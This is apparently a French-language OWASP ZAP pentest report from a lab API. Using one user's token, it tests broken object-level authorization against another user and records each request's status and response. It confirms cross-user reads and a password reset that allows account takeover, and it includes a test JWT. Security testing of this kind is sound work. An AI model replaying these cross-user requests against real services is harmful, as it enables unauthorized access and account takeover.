# OWASP ZAP - Tests BOLA/IDOR a deux utilisateurs

Comptes : `alice_zap` (`tokenA`) ciblant `bob_zap` et `bobZapBook` via ZAP 2.17.1 (`core/action/sendRequest`).

## GET /books/v1/bobZapBook avec tokenA
- Statut HTTP : `HTTP/1.1 200 OK`
- Classification : `CONFIRMED VULNERABILITY`
- Reponse : `{"book_title": "bobZapBook", "owner": "bob_zap", "secret": "bob-zap-secret"}`

## GET /users/v1/bob_zap avec tokenA
- Statut HTTP : `HTTP/1.1 200 OK`
- Classification : `CONFIRMED VULNERABILITY`
- Reponse : `{"username": "bob_zap", "email": "bob_zap@p21.local"}`

## PUT /users/v1/bob_zap/email avec tokenA
- Statut HTTP : `HTTP/1.1 204 NO CONTENT`
- Classification : `INCONCLUSIVE (verifier persistance ci-dessous)`
- Reponse : ``

## Verification persistance bob_zap apres PUT email
- Statut HTTP : `HTTP/1.1 200 OK`
- Classification : `ATTACK REJECTED (email de bob_zap inchange)`
- Reponse : `{"username": "bob_zap", "email": "bob_zap@p21.local"}`

## Verification persistance alice_zap apres PUT email
- Statut HTTP : `HTTP/1.1 200 OK`
- Classification : `NOTE TECHNIQUE (le handler modifie sub du JWT soit alice_zap)`
- Reponse : `{"username": "alice_zap", "email": "zap_hacked@p21.local"}`

## PUT /users/v1/bob_zap/password avec tokenA (destructif)
- Statut HTTP : `HTTP/1.1 204 NO CONTENT`
- Classification : `CONFIRMED VULNERABILITY`
- Reponse : ``

## Verification prise de controle login bob_zap avec nouveau mot de passe
- Statut HTTP : `HTTP/1.1 200 OK`
- Classification : `CONFIRMED VULNERABILITY`
- Reponse : `{"auth_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjE3OTYyMjc3NTYsImlhdCI6MTc5NjIyNTk1Niwic3ViIjoiYm9iX3phcCJ9.6EUFENyNy_JdRLq5fU9YUg6lN4YC3tO7hchC80mOm8I", "message": "Successfully logged in.", "status": "success"}`

## DELETE /users/v1/bob_zap avec tokenA non-admin (apres reset /createdb)
- Statut HTTP : `HTTP/1.1 401 UNAUTHORIZED`
- Classification : `ATTACK REJECTED`
- Reponse : `{ "status": "fail", "message": "Only Admins may delete users!"}`
